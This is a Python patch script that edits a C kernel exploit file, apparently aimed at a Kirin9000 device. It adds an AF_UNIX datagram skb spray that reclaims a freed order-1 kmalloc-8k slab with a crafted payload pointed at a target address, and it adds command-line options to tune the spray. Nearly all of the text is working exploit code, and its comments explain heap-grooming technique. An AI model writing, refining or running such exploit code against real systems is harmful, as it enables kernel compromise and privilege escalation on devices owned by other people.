p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

# ---------------------------------------------------------------- skb spray
s = s.replace('''static void free_spray(void)''',
'''/* ------------------------------------------------------------------------
 * skb spray: the reclaim medium that actually matches the freed slab.
 *
 * An order-1 slab handed back by SLUB lands on the buddy allocator's *order-1*
 * free list, and __rmqueue() only walks up from the requested order.  A 4 KiB
 * anonymous fault (order 0) therefore never touches it while any order-0 page
 * exists -- which is why the anon-page spray could not work.
 *
 * A queued AF_UNIX SOCK_DGRAM datagram is different: __alloc_skb() does
 * kmalloc_reserve(len + SKB_DATA_ALIGN(sizeof(skb_shared_info))), so a ~7900
 * byte datagram allocates from the kmalloc-8k cache, whose slabs are order-1
 * with exactly one object each (new_slab() -> alloc_pages(order 1), LIFO off the
 * buddy free list).  The user data is copied at offset 0 of that object, and the
 * object stays allocated while the datagram is queued and never received.
 *
 * Data capacity per object is 8192 - 0x140ish, so a few slot positions past
 * ~0x1EC0 cannot be written; those stay zero from the skb_shared_info area and
 * are harmless (rb_left == 0 -> parent NULL -> no deref).
 * ---------------------------------------------------------------------- */
#define SKB_LEN 7872
#define SKB_MAX_FDS 2048

static int g_skb_fds[SKB_MAX_FDS];
static int g_skb_nfds;
static int g_skb_sent;

static int skb_spray(uint64_t target, int nsock, int per)
{
    unsigned char *pl = malloc(8192);
    size_t alloc = 0;
    int sent = 0;

    if (!pl)
        return 0;
    build_payload(pl, SKB_LEN, target);   /* positions past SKB_LEN stay zero */

    for (int i = 0; i < nsock; i++) {
        int sv[2];
        int snd = 1 << 20;
        if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0)
            break;
        setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        if (g_skb_nfds + 2 > SKB_MAX_FDS) {
            close(sv[0]);
            close(sv[1]);
            break;
        }
        g_skb_fds[g_skb_nfds++] = sv[0];
        g_skb_fds[g_skb_nfds++] = sv[1];
        for (int k = 0; k < per; k++) {
            ssize_t r = send(sv[0], pl, SKB_LEN, MSG_DONTWAIT | MSG_NOSIGNAL);
            if (r != SKB_LEN)
                break;               /* send buffer full */
            sent++;
            alloc += 8192;
        }
    }
    g_skb_sent += sent;
    free(pl);
    logf_("  skb spray: +%d queued objects (%.1f MiB), %d sockets, total %d\\n",
          sent, (double)alloc / (1024.0 * 1024.0), g_skb_nfds / 2, g_skb_sent);
    return sent;
}

static void skb_release(void)
{
    for (int i = 0; i < g_skb_nfds; i++)
        close(g_skb_fds[i]);
    g_skb_nfds = 0;
    g_skb_sent = 0;
}

static void free_spray(void)''')

# ------------------------------------------------------- use it per stage
s = s.replace('''    for (int stage = 0; stage < cfg->stages; stage++) {
        n = spray_pages(cfg->target, per);
        usleep((useconds_t)cfg->stage_ms * 1000);
    }
    usleep((useconds_t)cfg->rcu_wait_ms * 1000);
    n = spray_pages(cfg->target, per);''',
'''    for (int stage = 0; stage < cfg->stages; stage++) {
        skb_spray(cfg->target, cfg->skb_socks, cfg->skb_per);
        if (!cfg->skb_only)
            n = spray_pages(cfg->target, per);
        usleep((useconds_t)cfg->stage_ms * 1000);
    }
    usleep((useconds_t)cfg->rcu_wait_ms * 1000);
    skb_spray(cfg->target, cfg->skb_socks, cfg->skb_per);
    if (!cfg->skb_only)
        n = spray_pages(cfg->target, per);''')

s = s.replace('''    int stages;        /* spray stages (interleaved with stage_ms sleeps) */
    int stage_ms;''',
              '''    int stages;        /* spray stages (interleaved with stage_ms sleeps) */
    int stage_ms;
    int skb_socks;     /* AF_UNIX socketpairs per stage */
    int skb_per;       /* datagrams per socket */
    int skb_only;      /* skip the (ineffective) anon-page spray */''')
s = s.replace('''    cfg.stages = 30;
    cfg.stage_ms = 20;''',
              '''    cfg.stages = 30;
    cfg.stage_ms = 20;
    cfg.skb_socks = 8;
    cfg.skb_per = 40;
    cfg.skb_only = 0;''')
s = s.replace('''        else if (!strcmp(argv[i], "--stage-ms") && i + 1 < argc)
            cfg.stage_ms = atoi(argv[++i]);''',
              '''        else if (!strcmp(argv[i], "--stage-ms") && i + 1 < argc)
            cfg.stage_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-socks") && i + 1 < argc)
            cfg.skb_socks = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-per") && i + 1 < argc)
            cfg.skb_per = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-only"))
            cfg.skb_only = 1;''')

# needed headers
s = s.replace('#include <sys/resource.h>', '#include <sys/resource.h>\n#include <sys/socket.h>')

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
